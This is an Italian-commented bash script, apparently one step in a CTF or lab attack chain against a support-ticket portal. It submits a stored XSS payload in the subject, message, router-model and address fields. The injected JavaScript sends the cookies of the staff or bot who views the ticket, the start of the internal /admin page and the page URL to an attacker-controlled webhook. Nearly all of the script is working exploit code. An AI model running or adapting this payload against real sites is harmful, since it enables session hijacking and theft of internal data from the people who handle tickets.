#!/bin/bash
# Stored XSS -> bot/agente. Inietta payload beacon in TUTTI i campi del ticket.
# Richiede cookies.txt. Uso: ./27_xss_bot.sh https://webhook.site/<TOKEN>
B="${B:-http://154.57.164.78:39263}"
C="cookies.txt"
HOOK="${1}"

[[ -z "$HOOK" ]] && { echo "Uso: $0 https://webhook.site/<token>"; exit 1; }
[[ -f "$C" ]] || { echo "[-] cookies.txt mancante, esegui ./15_auth_recon.sh"; exit 1; }

# sessione valida?
curl -s -b "$C" "$B/tickets/10042" | grep -q "Redirecting to /login" && { echo "[-] sessione scaduta, rilancia ./15_auth_recon.sh"; exit 1; }

TAG="xss$RANDOM"
# beacon: img (semplice) + fetch che esfiltra cookie e una pagina interna
JS="new Image().src='${HOOK}/?t=${TAG}&c='+encodeURIComponent(document.cookie);fetch('/admin').then(r=>r.text()).then(t=>fetch('${HOOK}/?t=${TAG}&admin='+encodeURIComponent(t.slice(0,500))));fetch('${HOOK}/?t=${TAG}&url='+encodeURIComponent(location.href));"
XSS="<img src=x onerror=\"${JS}\"><script>${JS}</script>"

echo "[*] Hook : ${HOOK}"
echo "[*] Tag  : ${TAG}  (cercalo nei colpi in arrivo)"
echo "[*] Invio ticket con XSS in subject/message/routerModel/serviceAddress..."

loc=$(curl -s -D - -o /dev/null -b "$C" "$B/tickets" \
  --data-urlencode "subject=${XSS}" \
  --data-urlencode "message=${XSS}" \
  --data-urlencode "issueType=Outage" \
  --data-urlencode "affectedService=Home fiber" \
  --data-urlencode "priority=Emergency - no connectivity" \
  --data-urlencode "routerModel=${XSS}" \
  --data-urlencode "serviceAddress=${XSS}" \
  --data-urlencode "contactMethod=Portal reply" \
  | grep -i '^location:' | tr -d '\r' | awk '{print $2}')

echo "[*] Ticket creato -> ${loc:-?}"
echo "[*] ADESSO guarda webhook.site: se arriva un colpo con t=${TAG} -> XSS eseguito dal bot!"
echo "    - parametro c=  -> cookie dell'agente"
echo "    - parametro admin= -> inizio della pagina /admin vista dall'agente"
echo "[i] Se non arriva nulla entro qualche minuto: o non c'e' bot, o i campi sono tutti escaped anche lato agente."
